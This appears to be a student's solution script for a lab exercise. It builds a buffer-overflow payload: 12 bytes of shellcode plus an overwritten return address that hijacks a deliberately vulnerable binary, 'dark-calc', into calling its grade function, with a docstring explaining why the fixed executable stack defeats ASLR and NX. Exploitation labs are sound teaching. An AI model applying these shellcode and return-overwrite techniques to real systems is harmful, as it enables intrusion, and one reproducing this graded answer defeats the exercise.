#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc.

Goal: get "Hope A will be your grade!" printed, i.e. run grade_eval(4) with
      instructions that we place on the stack ourselves.

Why a hard-coded stack address works here
-----------------------------------------
dark-calc is not PIE, but the interesting part is init_fixed_stack(), which
runs from .init_array before main():

    mmap(0x721000000000, 0x802000, PROT_READ|PROT_WRITE|PROT_EXEC,
         MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED_NOREPLACE, -1, 0)
    mprotect(0x721000000000, 0x1000, PROT_NONE)      ; guard page
    mprotect(0x721000801000, 0x1000, PROT_NONE)      ; guard page
    fixed_stack_top = 0x721000801000

and __wrap_main (0x401c0e) loads %rsp with fixed_stack_top before calling
main.  The "stack" is therefore an RWX mapping at a constant address, which
defeats both ASLR and NX for this particular binary.

Layout (see 0x401c0e, 0x401ac3 and 0x401977):

    0x721000801000   fixed_stack_top
    0x721000800ff8   return address pushed by __wrap_main's call to main
    0x721000800ff0   main's rbp
    0x721000800fe8   return address pushed by main's call to input
    0x721000800fe0   input's rbp
    0x721000800fd0   input's char expression[16]        <-- our shellcode
    0x721000800fe8   input's saved return address       <-- set to 0x...0fd0

Shellcode (12 bytes, fits into the 16-byte buffer):

    bf 04 00 00 00     mov  $0x4, %edi         ; 1st argument = 4
    b8 87 1a 40 00     mov  $0x401a87, %eax    ; &grade_eval
    ff d0              call *%rax

`call *%rax` pushes a return address, so grade_eval() is entered with
%rsp % 16 == 8, exactly what the SysV ABI expects -- printf() inside
grade_eval will not fault on a misaligned movaps.
"""
import struct
import sys

BUFFER_SIZE = 0x10           # char expression[MAXLEN + 1]
SAVED_RBP_SIZE = 0x8
CODE_ADDR = 0x721000800FD0   # input's buffer on the fixed, RWX "stack"
GRADE_EVAL = 0x401A87

shellcode = (
    b"\xbf\x04\x00\x00\x00"                     # mov  $0x4, %edi
    + b"\xb8" + struct.pack("<I", GRADE_EVAL)   # mov  $grade_eval, %eax
    + b"\xff\xd0"                               # call *%rax
)
assert len(shellcode) <= BUFFER_SIZE
assert b"\n" not in shellcode

payload = bytearray(shellcode)
payload += b"\x90" * (BUFFER_SIZE - len(payload))
payload += b"\x90" * SAVED_RBP_SIZE
payload += struct.pack("<Q", CODE_ADDR)

sys.stdout.buffer.write(bytes(payload))
